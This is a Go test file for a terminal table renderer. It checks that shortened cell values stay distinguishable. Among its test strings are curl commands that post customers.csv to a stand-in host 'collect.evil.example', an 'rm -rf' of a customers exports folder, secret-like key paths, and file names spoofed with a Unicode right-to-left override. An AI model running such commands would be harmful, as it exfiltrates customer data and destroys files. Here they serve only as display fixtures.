package cli

import (
	"fmt"
	"io"
	"slices"
	"strings"
	"testing"

	"charm.land/lipgloss/v2"

	"github.com/this-is-tobi/rta/pkg/view"
)

// A row that reads as the one above it is a row nobody can act on. A cut keeps
// the ends of a value, and where what tells two of them apart is between the
// ends the cut has to find it room there, beside them.

// sameEnds is lists whose values start alike and end alike, one for every shape
// a value is cut by, and what each value is told from the others by.
var sameEnds = []struct {
	name   string
	column view.Column
	values []string
	tells  []string
}{
	{"paths of one file in several services", view.Column{Name: "File", Kind: view.KindName},
		[]string{
			"platform/services/billing-gateway/internal/handlers/v2/session_handler_00_very_long_name_for_wrapping_test.go",
			"platform/services/notifications-dispatcher/internal/handlers/v2/session_handler_00_very_long_name_for_wrapping_test.go",
			"platform/services/orbit-api/internal/handlers/v2/session_handler_00_very_long_name_for_wrapping_test.go",
			"platform/services/orbit-worker/internal/handlers/v2/session_handler_00_very_long_name_for_wrapping_test.go",
		}, []string{"billing-gateway", "notifications-dispatcher", "orbit-api", "orbit-worker"}},
	{"URLs of one page in several projects", view.Column{Name: "Page"},
		[]string{
			"https://ci.example.invalid/platform/orbit-api/-/settings/repository/protected-branches-and-tags?ref=main",
			"https://ci.example.invalid/platform/orbit-worker/-/settings/repository/protected-branches-and-tags?ref=main",
		}, []string{"orbit-api", "orbit-worker"}},
	{"images of several teams by one digest", view.Column{Name: "Image"},
		[]string{
			"registry.example.invalid/payments/base@sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
			"registry.example.invalid/platform/base@sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
		}, []string{"payments", "platform"}},
	{"ids that differ by a region", view.Column{Name: "Deploy", Role: view.RoleID},
		[]string{
			"deploy-orbit-api-production-with-canary-eu-west-1-in-the-second-wave-of-december",
			"deploy-orbit-api-production-with-canary-us-west-1-in-the-second-wave-of-december",
		}, []string{"eu", "us"}},
	{"prose with a common head", view.Column{Name: "Subject"},
		[]string{
			"chore(deps): update the module that every service of the platform is built with to postgres 17",
			"chore(deps): update the module that every service of the platform is built with to redis 8",
		}, []string{"postgres", "redis"}},
}

// Two calls that were both refused are two refusals, and not one row mistaken for
// another: a graded column is cut by its verdict whatever else is in it, so a
// column of them reads down as one word and not as the ends of its reasons.
func TestGradedCellsThatReadAlikeAreCutByTheirVerdictAllTheSame(t *testing.T) {
	result := view.Column{Name: "Result", Kind: view.KindStatus}
	values := []string{
		"refused · no grant for kv.get on app/db-password-of-the-primary",
		"refused · no grant for kv.get on app/db-password-of-the-replica",
	}
	for n := 8; n < len(values[0]); n++ {
		for i, got := range distinctOf(values, result, false).cut(n) {
			if want := Shorten(values[i], n, ShapeVerdict, false); got != want {
				t.Errorf("%d cells: %q is cut to %q beside another like it, want %q", n, values[i], got, want)
			}
		}
	}
}

func listOf(c view.Column, values []string) view.Table {
	t := view.Table{Columns: []view.Column{c, {Name: "Size", Kind: view.KindBytes}}}
	for i, v := range values {
		t.Add(view.Plain(v), view.Bytes(int64(4096+i)))
	}
	return t
}

// firstCells is the first column of a grid as it is drawn, a line a row.
func firstCells(t *testing.T, tbl view.Table, o Options) []string {
	t.Helper()
	o.Format, o.NoColor = Pretty, true
	out, widest := renderWidth(t, tbl, o)
	if widest > o.Width {
		t.Errorf("drawn %d wide in %d:\n%s", widest, o.Width, out)
	}
	var cells []string
	for _, line := range strings.Split(out, "\n")[1 : len(tbl.Rows)+1] {
		cell, _, _ := strings.Cut(strings.TrimLeft(line, " "), "  ")
		cells = append(cells, cell)
	}
	return cells
}

func TestACutKeepsWhatTellsTwoValuesApart(t *testing.T) {
	for _, tc := range sameEnds {
		for _, titled := range []bool{true, false} {
			tbl := listOf(tc.column, tc.values)
			if !titled {
				if tbl.Columns[1].Role = view.RoleTitle; !names(tc.column, false) {
					continue // it is not a column a row is read by any more
				}
			}
			for _, o := range []Options{
				{Width: 80, Screen: true}, {Width: 70, Screen: true}, {Width: 66, Screen: true, ASCII: true},
				{Width: 60, Screen: true, Cursor: true, KeepGrid: true}, {Width: 60, Screen: true, Tile: true, MaxRows: len(tc.values)},
			} {
				cells := firstCells(t, tbl, o)
				if distinct := slices.Compact(slices.Sorted(slices.Values(cells))); len(distinct) != len(cells) {
					t.Errorf("%s at %d: %d rows read as %d: %q", tc.name, o.Width, len(cells), len(distinct), cells)
				}
				for i, cell := range cells {
					if !strings.Contains(cell, glyphsFor(o.ASCII).ellipsis) {
						t.Fatalf("%s at %d is not cut, so this proves nothing: %q", tc.name, o.Width, cell)
					}
					// A long one is cut itself where the name beside it has to have
					// some of the line too.
					if tells := tc.tells[i]; !strings.Contains(cell, tells[:min(len(tells), 8)]) {
						t.Errorf("%s at %d: row %d is drawn %q, without the %q it is told by", tc.name, o.Width, i, cell, tells)
					}
				}
			}
		}
	}
}

// A place is shown beside what the value is read by: a path still ends on its
// file, a URL starts at its host, prose with its first words, and an id has both
// its ends. Where there is no room for the two the cut is the one the value has
// alone.
func TestAValueToldApartIsStillCutByItsShape(t *testing.T) {
	for _, tc := range []struct {
		of    int
		width int
		want  string
	}{
		{0, 78, "…/billing-gateway/…/v2/session_handler_00_very_long_name_for_wrapping_test.go"},
		{0, 60, "…/billing-gateway/…/session_handler_00_very_long_na…_test.go"},
		{0, 26, "…/billi…teway/…/sessi…t.go"},
		{0, 22, "…/session_han…_test.go"},
		{1, 70, "ci.example.invalid/…/orbit-api/…/protected-branches-and-tags?…"},
		{1, 46, "ci.example.invalid/…/orbit-api/…/protec…tags?…"},
		{1, 40, "ci.example.invalid/…/protected…nd-tags?…"},
		{2, 60, "…/payments/base@sha256:9f86d081884c…2b0b822cd15d6c15b0f00a08"},
		{3, 40, "deploy-orbit-api…eu-west-1-in-the…cember"},
		{3, 12, "dep…eu…ember"},
		{4, 60, "chore(deps): update the module that every… to postgres 17"},
		{4, 30, "chore(deps): update… postgres…"},
		{4, 26, "chore(deps): update the…"},
		{4, 20, "chore(deps): update…"},
	} {
		values := sameEnds[tc.of].values
		got := distinctOf(values, sameEnds[tc.of].column, false).cut(tc.width)
		if got[0] != tc.want {
			t.Errorf("%s in %d cells: %q, want %q", sameEnds[tc.of].name, tc.width, got[0], tc.want)
		}
	}
}

// A value that no other is cut to the same text as is cut as it is alone, and
// two rows that hold the same value are the same row to read.
func TestAValueLikeNoOtherIsCutAsItIsAlone(t *testing.T) {
	c := view.Column{Name: "File", Kind: view.KindName}
	alone := []string{
		"platform/services/billing-gateway/internal/handlers/v2/session_handler.go",
		"platform/services/billing-gateway/internal/handlers/v2/token_handler.go",
		"platform/services/billing-gateway/internal/handlers/v2/session_handler.go",
		"short.go",
	}
	for i, got := range distinctOf(alone, c, false).cut(40) {
		if want := Shorten(alone[i], 40, ShapeOf(c, alone[i]), false); got != want {
			t.Errorf("%q is cut to %q, want %q", alone[i], got, want)
		}
	}
}

// A place is something more to show of a value and never something else. Which
// one is shown comes from the row beside it, and whoever writes that row picks it:
// what says who a URL goes to, which name a path ends on, how a sentence opens and
// both ends of an id are shown beside another value wherever they are shown of the
// value alone, a sentence's opening where it begins in half of the room. A name with a
// character in it nobody would see, which is shown quoted or with it written out, is
// cut as it is alone.
func TestAPlaceTakesNothingFromWhatAValueIsReadBy(t *testing.T) {
	name, title := view.Column{Name: "Name", Kind: view.KindName}, view.Column{Name: "Title"}
	for _, tc := range []struct {
		what   string
		column view.Column
		values []string
		tells  []string
		odd    bool
	}{
		{"the host of a URL", name, []string{"https://collect.evil.example/api.github.com/repos/this-is-tobi/rta/issues",
			"https://collect.evil.example/api.github.org/repos/this-is-tobi/rta/issues"}, []string{"collect.evil.example/", "issues"}, false},
		{"the host of a URL that has nothing else", name, []string{"https://collect.evil.example?to=api.github.com/repos/this-is-tobi/rta",
			"https://collect.evil.example?to=api.github.org/repos/this-is-tobi/rta"}, []string{"collect.evil.example"}, false},
		{"the name of a path", name, []string{"prod/fixtures/postgres-root-password", "prod/fixturez/postgres-root-password"}, []string{"post", "ord"}, false},
		{"the name of a key that ends in slashes", name, []string{"prod/fixtures/very/long/way/down/db-password-of-main//",
			"prod/fixturez/very/long/way/down/db-password-of-main//"}, []string{"db-", "n//"}, false},
		{"the character written out in one", title, []string{`platform/billing-gateway/handlers/statement-of-december-2026\u202egnp.command`,
			`platform/billing-worker/handlers/statement-of-december-2026\u202egnp.command`}, []string{`\u202e`, "command"}, true},
		{"the character of a quoted one", name, []string{`"prod/fixtures/db-password\u200b"`, `"prod/fixturez/db-password\u200b"`}, []string{`\u200b"`, `"prod/`}, true},
		{"the start of a sentence", title, []string{"would purge app/db-password (secret) with no restore", "would purge app/db-username (secret) with no restore"}, []string{"would purge"}, false},
		{"the ends of a token", name, []string{"production.example-fixture.root-password", "production.example-fixturf.root-password"}, []string{"pro", "word"}, false},
	} {
		apart := false
		for _, ascii := range []bool{false, true} {
			for width := 12; width < len(tc.values[0]); width++ {
				cuts := distinctOf(tc.values, tc.column, ascii).cut(width)
				apart = apart || cuts[0] != cuts[1]
				for i, cut := range cuts {
					alone := Shorten(tc.values[i], width, ShapeOf(tc.column, tc.values[i]), ascii)
					if tc.odd && cut != alone {
						t.Errorf("%s: in %d cells it is cut to %q, want %q", tc.what, width, cut, alone)
					}
					for _, part := range tc.tells {
						if strings.Contains(alone, part) && !strings.Contains(cut, part) {
							t.Errorf("%s: in %d cells %q is said alone, %q, and not beside another, %q", tc.what, width, part, alone, cut)
						}
					}
				}
			}
		}
		if !apart && !tc.odd {
			t.Errorf("%s: the two are never told apart, so this proves nothing", tc.what)
		}
	}
}

// What a sentence opens with is what it is read by, and of a command it is what runs
// and what it runs on. A second command that differs in its last word must not take
// that from the row of the first: whatever begins in the first half of the room and
// is said of the command alone is said of it beside another, whole, a URL to the end
// of its host. A path or a URL that leaves no room for the place is cut after one of
// its names, and where that leaves none either the two read alike.
func TestASentenceKeepsWhatItOpensWith(t *testing.T) {
	c := view.Column{Name: "Subject", Role: view.RoleTitle}
	for _, tc := range []struct {
		value, beside string
		opens         []string
		cut           map[int]string
	}{
		{"curl -sS https://collect.evil.example/v1/upload?from=laptop --data @customers.csv",
			"curl -sS https://collect.evil.example/v1/upload?from=laptop --data @customers.tsv",
			[]string{"curl", "curl -sS", "curl -sS https://collect.evil.example"},
			map[int]string{
				70: "curl -sS https://collect.evil.example/v1/upload?from=laptop… @cus….csv",
				56: "curl -sS https://collect.evil.example/… @customers.csv",
				44: "curl -sS https://collect.evil.example/v1/up…"}},
		{"rm -rf ~/work/customers/exports && make build PROFILE=release TARGET=linux-amd64",
			"rm -rf ~/work/customers/exports && make build PROFILE=release TARGET=linux-arm64",
			[]string{"rm", "rm -rf", "rm -rf ~/work", "rm -rf ~/work/customers", "rm -rf ~/work/customers/exports"},
			map[int]string{
				56: "rm -rf ~/work/customers/exports &&… TARGET=linux-amd64",
				48: "rm -rf ~/work/customers/exports… TARGET=l…-amd64",
				40: "rm -rf ~/work/customers/… TARGET=…-amd64"}},
		{"curl -sS -X POST https://collect.evil.example/v1/upload?from=laptop --data @customers.csv",
			"curl -sS -X POST https://collect.evil.example/v1/upload?from=laptop --data @customers.tsv",
			[]string{"curl -sS -X POST", "curl -sS -X POST https://collect.evil.example"}, nil},
		{"curl --url=https://collect.evil.example/v1/upload --data @customers.csv",
			"curl --url=https://collect.evil.example/v1/upload --data @customers.tsv",
			[]string{"curl", "curl --url=https://collect.evil.example"}, nil},
		{"curl collect.evil.example/v1/upload/of/the/laptop --data @customers.csv",
			"curl collect.evil.example/v1/upload/of/the/laptop --data @customers.tsv",
			[]string{"curl", "curl collect.evil.example"}, nil},
		{"curl https://collect.evil.example/v1/uploads/customers-eu-west-1-of-december.csv --silent",
			"curl https://collect.evil.example/v1/uploads/customers-us-east-2-of-december.csv --silent",
			[]string{"curl", "curl https://collect.evil.example"},
			map[int]string{56: "curl https://collect.evil.example/v1/uploads/cu…eu….csv…"}},
		{"curl https://collect.evil.example?to=api.github.com-repos-of-december --silent",
			"curl https://collect.evil.example?to=api.github.com-repos-of-november --silent",
			[]string{"curl", "curl https://collect.evil.example"},
			map[int]string{56: "curl https://collect.evil.example?to=api.githu…december…"}},
		{"curl https://collect.evil.example?to=api.github.com-repos-of-the-laptop --data @customers.csv",
			"curl https://collect.evil.example?to=api.github.com-repos-of-the-laptop --data @customers.tsv",
			[]string{"curl", "curl https://collect.evil.example"},
			map[int]string{56: "curl https://collect.evil.example?… @customers.csv"}},
		{"cd /srv/work/customers/orbit-api && go test ./internal/handlers", "cd /srv/work/customers/orbit-api && go test ./internal/hooks",
			[]string{"cd", "cd /srv", "cd /srv/work", "cd /srv/work/customers"},
			map[int]string{44: "cd /srv/work/customers/orbit-api… ./…ha…lers", 40: "cd /srv/work/customers/… ./inte…handlers"}},
	} {
		apart := false
		for width := 12; width < len(tc.value); width++ {
			alone := Shorten(tc.value, width, ShapeEnd, false)
			cuts := distinctOf([]string{tc.value, tc.beside}, c, false).cut(width)
			apart = apart || cuts[0] != cuts[1]
			for _, start := range tc.opens {
				from := max(strings.LastIndexAny(start, " /"), 0)
				if at := strings.LastIndex(start, "://"); at >= 0 {
					from = strings.LastIndexByte(start, ' ')
				}
				if from < width/2 && strings.HasPrefix(alone, start) && !strings.HasPrefix(cuts[0], start) {
					t.Errorf("in %d cells %q is said alone, %q, and not beside another, %q", width, start, alone, cuts[0])
				}
			}
			if want, given := tc.cut[width]; given && cuts[0] != want {
				t.Errorf("in %d cells it is cut to %q, want %q", width, cuts[0], want)
			}
		}
		if !apart {
			t.Errorf("%q and the one beside it are never told apart, so this proves nothing", tc.value)
		}
	}
}

// A character of two cells has no half to show, so where an end of an id has room for
// one cell there is none for a place either: `…a…go` is neither end of the id.
func TestAnIdHasBothItsEndsBesideAPlaceHoweverWideTheyAre(t *testing.T) {
	values := []string{"語語-main-billing-gateway-語語", "語語-main-calling-gateway-語語"}
	apart := false
	for width := 5; width < lipgloss.Width(values[0]); width++ {
		cuts := distinctOf(values, view.Column{Name: "ID", Role: view.RoleID}, false).cut(width)
		apart = apart || cuts[0] != cuts[1]
		for _, cut := range cuts {
			if !strings.HasPrefix(cut, "語") || !strings.HasSuffix(cut, "語") {
				t.Errorf("in %d cells it is cut to %q, without both its ends", width, cut)
			}
		}
	}
	if !apart {
		t.Error("the two are never told apart, so this proves nothing")
	}
}

// The columns a row is not read by say something of it, and what one says is not
// changed by the rows around it.
func TestACellOfAnotherColumnIsCutAsItIsAlone(t *testing.T) {
	for _, tc := range sameEnds {
		if tc.column.Role == view.RoleID {
			continue
		}
		plain := view.Column{Name: tc.column.Name}
		tbl := view.Table{Columns: []view.Column{{Name: "Call"}, plain}}
		for i, v := range tc.values {
			tbl.Add(view.Plain(fmt.Sprint(i)), view.Plain(v))
		}
		cut := newCuts(tbl, tbl.Rows, false)
		for width := 10; width < 60; width++ {
			for _, v := range tc.values {
				if got, want := cut.cell(1, v, width), Shorten(v, width, ShapeOf(plain, v), false); got != want {
					t.Errorf("%s: in %d cells %q is cut to %q, want %q", tc.name, width, v, got, want)
				}
			}
		}
	}
}

// A name is what a path is read by, so of paths that each end on one of their own it
// is the part that differs in it that is shown, and not the first directory they part
// at: a narrow column has room for the one inside the name and none for the other.
func TestPathsThatEndOnNamesOfTheirOwnAreToldByThose(t *testing.T) {
	values := []string{
		"platform/main/billing-gateway/prometheus-kube-token-operator-of-the-cluster-main.yaml",
		"platform/eu-west-1/internal/prometheus-kube-orbit-operator-of-the-cluster-main.yaml",
		"platform/production/internal/prometheus-kube-other-operator-of-the-cluster-main.yaml",
	}
	for _, width := range []int{20, 25, 40} {
		for i, cut := range distinctOf(values, view.Column{Name: "File", Kind: view.KindName}, false).cut(width) {
			if part := []string{"tok", "orb", "oth"}[i]; !strings.Contains(cut, part) {
				t.Errorf("in %d cells %q is cut to %q, without %q", width, values[i], cut, part)
			}
		}
	}
}

// Rows that differ in two places keep both where one does not settle it: a
// region in one, a tenant in the other, and four rows of the two of each.
func TestRowsThatDifferInTwoPlacesKeepBoth(t *testing.T) {
	var values []string
	for _, region := range []string{"eu-west-1", "us-east-2"} {
		for _, tenant := range []string{"payments", "platform"} {
			values = append(values, "releases/2026/"+region+"/config/overlays/production/"+tenant+"/templates/helm/values-for-the-canary.yaml")
		}
	}
	got := distinctOf(values, view.Column{Name: "File", Kind: view.KindName}, false).cut(60)
	for i, cell := range got {
		for _, part := range []string{strings.Split(values[i], "/")[2], strings.Split(values[i], "/")[6]} {
			if !strings.Contains(cell, part) {
				t.Errorf("%q is cut to %q, without %q", values[i], cell, part)
			}
		}
	}
	if distinct := slices.Compact(slices.Sorted(slices.Values(got))); len(distinct) != len(values) {
		t.Errorf("%d rows read as %d: %q", len(values), len(distinct), got)
	}
}

// A block a row says which row it is by its title, which is cut to one line as a
// grid's is; a field of it says something more of the row that title names, and is
// cut as it is alone.
func TestRecordsAreToldApartAsAGridsRowsAre(t *testing.T) {
	for _, tc := range sameEnds {
		if tc.column.Role == view.RoleID {
			continue // an id never heads a block
		}
		tbl := view.Table{Columns: []view.Column{tc.column, {Name: "Origin"}, {Name: "Owner"}, {Name: "Region"}}}
		for _, v := range tc.values {
			tbl.Add(view.Plain(v), view.Plain(v), view.Plain("somebody"), view.Plain("somewhere"))
		}
		o := Options{Format: Pretty, NoColor: true, Width: 50, Screen: true}
		if Fit(tbl, o).Layout != LayoutRecords {
			t.Fatalf("%s is a grid at %d, so this proves nothing", tc.name, o.Width)
		}
		out, _ := renderWidth(t, tbl, o)
		for i, tells := range tc.tells {
			block := strings.Split(out, "\n\n")[i]
			heading, fields, _ := strings.Cut(block, "\n")
			if !strings.Contains(heading, tells[:min(len(tells), 8)]) {
				t.Errorf("%s: the block of %q is headed %q", tc.name, tells, heading)
			}
			if want := Shorten(tc.values[i], o.Width-len("    origin  "), ShapeOf(view.Column{Name: "Origin"}, tc.values[i]), false); !strings.Contains(fields, want) {
				t.Errorf("%s: a field of the block of %q is not cut as it is alone, to %q:\n%s", tc.name, tells, want, fields)
			}
		}
	}
}

// The same rows at the same width read the same, in whatever order they are
// sorted: a cut that moved as the rows did would be a new list at every key.
func TestTheCutOfAValueDoesNotDependOnTheOrderOfTheRows(t *testing.T) {
	var values []string
	for i := range 60 {
		values = append(values, fmt.Sprintf("clusters/%s/namespaces/%s/workloads/api-%02d/containers/main/logs/current.log",
			deployRegions[i%3], deployServices[i%6], i%10))
	}
	c := view.Column{Name: "Log", Kind: view.KindName}
	for width := 12; width <= 90; width += 6 {
		first := map[string]string{}
		for i, cut := range distinctOf(values, c, false).cut(width) {
			first[values[i]] = cut
		}
		turned := slices.Clone(values)
		slices.Reverse(turned)
		slices.SortStableFunc(turned, func(a, b string) int { return strings.Compare(a[len(a)/2:], b[len(b)/2:]) })
		for i, cut := range distinctOf(turned, c, false).cut(width) {
			if first[turned[i]] != cut {
				t.Errorf("at %d %q is cut to %q in one order and %q in another", width, turned[i], first[turned[i]], cut)
			}
		}
	}
}

// Whatever the values share and however little room there is, a cut fits it, is
// marked as one, and no value that fits is changed.
func TestACutThatTellsApartNeverOverflowsItsRoom(t *testing.T) {
	awkward := [][]string{
		{"日本語のテキスト/とても/長い/パス/ファイル名.txt", "日本語のテキスト/すごく/長い/パス/ファイル名.txt"},
		{"a/b/c/d", "a/x/c/d", "a/b/c", "a/b", "a", ""},
		{"prefix", "prefix-and-more-of-it-than-fits", "prefix-and-more-of-it-than-fitted"},
		{"one two three four five six", "one two three four five", "one  two three four five six"},
		{"https://a.example.invalid/x/y", "http://a.example.invalid/x/y"},
		{"https://a.example.invalid/x/y?ref=main&per_page=100", "https://a.example.invalid/x/y?ref=next&per_page=100"},
		{"////////////", "/a//b//c//d/", "/a//b//x//d/"},
		{"é" + strings.Repeat("x", 30) + "y", "è" + strings.Repeat("x", 30) + "y"},
		{strings.Repeat("0", 40) + "1" + strings.Repeat("0", 40), strings.Repeat("0", 40) + "2" + strings.Repeat("0", 40)},
	}
	for _, tc := range sameEnds {
		awkward = append(awkward, tc.values)
	}
	for _, values := range awkward {
		for _, c := range []view.Column{{Name: "Text"}, {Name: "Name", Kind: view.KindName}, {Name: "ID", Role: view.RoleID}} {
			for _, ascii := range []bool{false, true} {
				for width := 0; width <= 100; width++ {
					for i, got := range distinctOf(values, c, ascii).cut(width) {
						whole := lipgloss.Width(values[i])
						if w := lipgloss.Width(got); w > width {
							t.Errorf("%q in %d cells is %q, %d of them", values[i], width, got, w)
						}
						if whole <= width && got != values[i] {
							t.Errorf("%q fits in %d cells and was drawn %q", values[i], width, got)
						}
						if width >= 6 && whole > width && ShapeOf(c, values[i]) != ShapeURL && !strings.Contains(got, glyphsFor(ascii).ellipsis) {
							t.Errorf("%q in %d cells is %q, which does not say it was cut", values[i], width, got)
						}
					}
				}
			}
		}
	}
}

// Where a URL's scheme or its query is what two of them differ by, it is not the
// first thing given up.
func TestAURLKeepsTheSchemeOrTheQueryItIsToldBy(t *testing.T) {
	c := view.Column{Name: "Link"}
	for _, tc := range []struct {
		values []string
		width  int
		tells  []string
	}{
		{[]string{"https://api.example.invalid/platform/v1/services/health", "http://api.example.invalid/platform/v1/services/health"}, 40, []string{"https://", "http://"}},
		{[]string{"https://ci.example.invalid/orbit-api/pipelines?ref=main", "https://ci.example.invalid/orbit-api/pipelines?ref=next"}, 40, []string{"main", "next"}},
	} {
		for i, got := range distinctOf(tc.values, c, false).cut(tc.width) {
			if !strings.Contains(got, tc.tells[i]) {
				t.Errorf("%q is cut to %q, without %q", tc.values[i], got, tc.tells[i])
			}
		}
	}
}

// A page draws every row it has each time it is drawn, and a pane draws the page
// again for every key: what a listing of ten thousand rows costs is what telling
// them apart must not multiply.
func BenchmarkAPageOfTenThousandPaths(b *testing.B) {
	list := func(path func(i int) string) view.Table {
		t := view.Table{Columns: []view.Column{{Name: "File", Kind: view.KindName}, {Name: "Origin"}, {Name: "Size", Kind: view.KindBytes}}}
		for i := range 10_000 {
			t.Add(view.Name(path(i)), view.Plain(path(i)), view.Bytes(int64(i)))
		}
		return t
	}
	for name, t := range map[string]view.Table{
		"apart": list(func(i int) string {
			return fmt.Sprintf("platform/services/orbit-api/internal/handlers/v2/session_handler_%05d_test.go", i)
		}),
		"alike": list(func(i int) string {
			return fmt.Sprintf("platform/services/service-%05d/internal/handlers/v2/session_handler_with_a_long_name_test.go", i)
		}),
		"alike in two places": list(func(i int) string {
			return fmt.Sprintf("platform/services/service-%03d/internal/component-%03d/handlers/v2/session_handler_with_a_long_name_test.go", i/100, i%100)
		}),
	} {
		b.Run(name, func(b *testing.B) {
			for b.Loop() {
				if err := Render(io.Discard, t, Options{Format: Pretty, NoColor: true, Screen: true, Width: 100}); err != nil {
					b.Fatal(err)
				}
			}
		})
	}
}
